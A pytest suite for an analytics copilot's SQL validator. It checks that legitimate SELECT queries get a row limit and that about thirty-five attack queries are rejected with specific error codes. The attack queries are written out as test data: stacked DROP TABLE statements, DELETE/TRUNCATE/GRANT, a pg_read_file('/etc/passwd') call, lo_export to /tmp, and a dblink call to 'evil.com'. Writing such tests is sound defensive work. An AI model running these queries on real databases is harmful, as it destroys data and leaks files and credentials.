"""
test_sql_validator.py - Adversarial & Regression Test Suite for copilot.validator (T3.7).

Runs 30+ adversarial and edge-case attack queries without requiring a database.
All adversarial queries MUST be rejected with the appropriate code.
Legitimate analytics queries MUST pass and have a LIMIT applied.
"""

import pytest
from copilot.validator import SqlRejected, validate_sql


# --------------------------------------------------------------------------
# Legitimate queries that MUST pass
# --------------------------------------------------------------------------

def test_valid_simple_select():
    sql = "SELECT account_id, district_id FROM analytics.dim_account"
    result = validate_sql(sql)
    assert "LIMIT 200" in result
    assert "analytics.dim_account" in result


def test_valid_select_with_aggregates():
    sql = """
    SELECT d.year, count(*) as txns, sum(f.amount) as total
    FROM analytics.fact_transactions f
    JOIN analytics.dim_date d ON d.date_key = f.date_key
    GROUP BY d.year
    """
    result = validate_sql(sql)
    assert "LIMIT 200" in result


def test_valid_select_respects_smaller_limit():
    sql = "SELECT loan_id FROM analytics.fact_loans LIMIT 10"
    result = validate_sql(sql)
    assert "LIMIT 10" in result


def test_valid_select_caps_excessive_limit():
    sql = "SELECT loan_id FROM analytics.fact_loans LIMIT 5000"
    result = validate_sql(sql, max_rows=200)
    assert "LIMIT 200" in result


def test_valid_with_cte():
    sql = """
    WITH summary AS (
        SELECT account_id, count(*) as cnt
        FROM analytics.fact_transactions
        GROUP BY account_id
    )
    SELECT account_id, cnt FROM summary
    """
    result = validate_sql(sql)
    assert "LIMIT 200" in result


# --------------------------------------------------------------------------
# Adversarial test cases that MUST be rejected
# --------------------------------------------------------------------------

@pytest.mark.parametrize("attack_query, expected_code", [
    # 1. Multi-statement attacks
    ("SELECT * FROM analytics.dim_account; DROP TABLE analytics.dim_account;", "not_single_statement"),
    ("SELECT 1; SELECT 2;", "not_single_statement"),

    # 2. DDL & DML attacks
    ("INSERT INTO analytics.fact_loans VALUES (1, 2, 3)", "not_select"),
    ("UPDATE analytics.fact_loans SET loan_amount = 0", "not_select"),
    ("DELETE FROM analytics.dim_date", "not_select"),
    ("TRUNCATE analytics.fact_transactions", "not_select"),
    ("DROP TABLE analytics.fact_loans", "not_select"),
    ("ALTER TABLE analytics.dim_account ADD COLUMN hacked text", "not_select"),
    ("GRANT ALL ON analytics.fact_loans TO public", "not_select"),

    # 3. Hidden DML in CTE
    ("WITH hacked AS (DELETE FROM analytics.dim_account RETURNING *) SELECT * FROM hacked", "forbidden_construct"),

    # 4. Accessing forbidden schemas
    ("SELECT * FROM raw.trans", "forbidden_schema"),
    ("SELECT * FROM raw.client", "forbidden_schema"),
    ("SELECT * FROM staging.trans", "forbidden_schema"),
    ("SELECT * FROM staging.account", "forbidden_schema"),
    ("SELECT * FROM pg_catalog.pg_user", "forbidden_construct"),
    ("SELECT * FROM information_schema.tables", "forbidden_construct"),

    # 5. Dangerous functions (RCE, DOS, Data Exfiltration)
    ("SELECT pg_sleep(100) FROM analytics.dim_account", "forbidden_construct"),
    ("SELECT pg_read_file('/etc/passwd') FROM analytics.dim_account", "forbidden_construct"),
    ("SELECT pg_ls_dir('.') FROM analytics.dim_account", "forbidden_construct"),
    ("SELECT lo_import('/tmp/exploit') FROM analytics.dim_account", "forbidden_construct"),
    ("SELECT lo_export(1, '/tmp/leak') FROM analytics.dim_account", "forbidden_construct"),
    ("SELECT dblink('host=evil.com', 'SELECT 1')", "forbidden_construct"),
    ("SELECT pg_terminate_backend(123)", "forbidden_construct"),
    ("SELECT version() FROM analytics.dim_account", "forbidden_function"),
    ("SELECT current_user FROM analytics.dim_account", "forbidden_function"),

    # 6. Unqualified table references (must qualify schema)
    ("SELECT * FROM fact_transactions", "forbidden_table"),
    ("SELECT * FROM dim_account", "forbidden_table"),

    # 7. Disallowed non-whitelisted tables
    ("SELECT * FROM analytics.unknown_secret_table", "forbidden_table"),

    # 8. Locking / execution constructs
    ("SELECT * FROM analytics.fact_loans FOR UPDATE", "forbidden_construct"),
    ("SELECT * FROM analytics.fact_loans FOR SHARE", "forbidden_construct"),
    ("SELECT * INTO new_table FROM analytics.fact_loans", "forbidden_construct"),
    ("EXPLAIN ANALYZE SELECT * FROM analytics.fact_loans", "forbidden_construct"),
    ("EXPLAIN SELECT * FROM analytics.fact_loans", "forbidden_construct"),

    # 9. Empty or whitespace queries
    ("", "parse_error"),
    ("   -- just a comment\n   ", "parse_error"),
])
def test_adversarial_queries_rejected(attack_query, expected_code):
    with pytest.raises(SqlRejected) as exc_info:
        validate_sql(attack_query)
    assert exc_info.value.code == expected_code


def test_valid_select_preserves_named_limit_parameter():
    sql = "SELECT loan_id FROM analytics.fact_loans ORDER BY loan_id LIMIT :top_n"
    result = validate_sql(sql, max_rows=200)
    assert "LIMIT :top_n" in result
    assert result.upper().count("LIMIT") == 1


def test_all_canonical_queries_pass_validator_without_duplicate_limit():
    from copilot.engine import CANONICAL_QUERIES

    for key, query in CANONICAL_QUERIES.items():
        safe = validate_sql(query, max_rows=200)
        assert safe.upper().count("LIMIT") == 1, f"{key} produced invalid LIMIT clause: {safe}"
